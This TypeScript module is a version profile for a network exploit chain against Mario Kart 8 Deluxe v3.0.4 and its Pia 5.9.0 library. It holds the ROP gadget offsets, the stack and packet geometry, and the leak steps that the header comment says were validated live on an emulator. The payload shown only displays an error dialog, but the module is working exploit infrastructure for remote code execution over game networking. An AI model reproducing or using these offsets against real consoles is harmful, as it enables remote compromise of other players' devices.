/**
 * MK8DX v3.0.4 / Pia 5.9.0 profile.
 *
 * v3.0.4 accepts plaintext Pia type-1 packets, so the chain is shorter:
 * K_pia tail leak (shared crypto) -> plaintext type-3 W leak -> 13 plaintext
 * L-5 fill creations + direct-echo main-base leak -> B-1 plaintext type-6
 * packet with qword-store ROP calling ShowApplicationError("...") -> park.
 * The B-1 ROP uses unchanged SDK gadgets (call sdk+0x39a068, park sdk+0x23794)
 * so the payload is byte-identical on v3.0.4 and v3.0.5; the profile's shifted
 * main-gadget offsets are retained for diagnostics.
 *
 * All offsets are main-relative offsets for the v3.0.4 main NSO as
 * specified in analysis/agent304A_v304_ts_chain_2026-12-23.md,
 * analysis/agent304B_multiversion_architecture_2026-12-23.md and
 * analysis/agent311_auto_version_detection_2026-12-23.md. The no-GDB
 * chain was live-validated on Ryujinx 1.4.0 (fw 23.5.0) on 2026-12-23:
 * K_pia -> W leak -> L-5 echo main_base=0x8504000 -> Error applet created.
 */

import type { MainOffsets, VersionProfile } from "../types.ts";

/** v3.0.4 B-1 / direct-echo geometry constants. */
export const V304_CHAIN = {
  /** Pia outer type-1 header size. */
  outerHeaderLen: 0x24,
  /** Protocol sub-message header size. */
  protoHeaderLen: 0x18,
  /** Maximum Pia raw datagram length (Packet validate `raw_len <= 0x5c0`). */
  maxRawLen: 0x5c0,
  /** Station registry count target (PiaCore+0x48 = N = 14). */
  stationTargetN: 14,
  /** Initial local station count is 1, so 13 plaintext creations fill to N. */
  creationCount: 13,
  /** Direct-echo sub-message geometry. */
  echoPaddingBodyLen: 0x560,
  echoTargetBodyOffset: 0x578,
  echoTargetBodyLen: 0x0c,
  echoRawLen: 0x5c0,
  /** B-1 LAN type-6 header size (after Pia protocol header). */
  b1LanHeaderLen: 0x18,
  /** Handler stack buffer B: saved x30 at B+0x360, SP/payload base U=B+0x368. */
  b1PayloadUBase: 0x368,
  /** One store gadget frame (x20, x19, x29, x30). */
  b1StoreFrameSize: 0x20,
  /** Call3 gadget frame. */
  b1CallFrameSize: 0x50,
  /** Fixed part of inner_len = store frames + final call frame. */
  b1InnerLenBase: 0x3b8,
  /** Maximum inner_len = maxRawLen - 0x54. */
  b1MaxInnerLen: 0x56c,
  /** Maximum qword stores that fit in 0x56c inner_len: floor((0x56c-0x3b8)/0x20). */
  b1MaxStores: 13,
  /** Text bytes that fit with both ApplicationErrorArg message fields populated. */
  b1MaxTextBytesForBothFields: 36
} as const;

export const V304_MAIN_OFFSETS: MainOffsets = {
  stationAddressVptr: 0x12d3560,
  fakeVptrV: 0x12d8270,
  invoker: 0xb45fdc,
  pivotMovSpX1: 0x1de5c9c,
  popG1: 0x1c40,
  popG2: 0x10cc,
  callG3: 0x6d3738,
  storeX1: 0x74dbc,
  writeGadget: 0x91803c,
  showApplicationError: 0x1b63770,
  parkLoop: 0x6a8428,
  longjmp: 0x1df0c64,
  scratch: 0x129b000,
  storeX20: 0x73c40,
  parkRet: 0x926ba4,
  l5EchoFunction: 0x9b251c,
  b1Type6Handler: 0x96d7b0,
  b1Read: 0x979200,
  b1Epilogue: 0x96d938,
  call2: 0x6c7f54
};

export const V304_PROFILE: VersionProfile = {
  arch: "aarch64",
  id: "3.0.4",
  aliases: ["v304", "304", "v3.0.4"],
  displayName: "MK8DX 3.0.4 / Pia 5.9.0",
  titleId: "0100152000022000",
  updateTitleId: "0100152000022800",
  piaBanner: "SDK MW+Nintendo+Pia-5_9_0",
  mainHashes: {
    compressedExefsSha256Prefix: "1bfbd1df"
  },
  sdkBaseFromMain: 0x1a49000,
  sdkShowApplicationError: 0x11a770,
  chain: "v304-b1-rop",
  features: {
    plaintextType1Accepted: true,
    requiresEncryptedType2: false,
    l3FirstPathMaxBodyLen: null
  },
  leak: {
    vptrLow12: 0x560,
    mainBaseAlignMask: 0xfff
  },
  offsets: V304_MAIN_OFFSETS
};
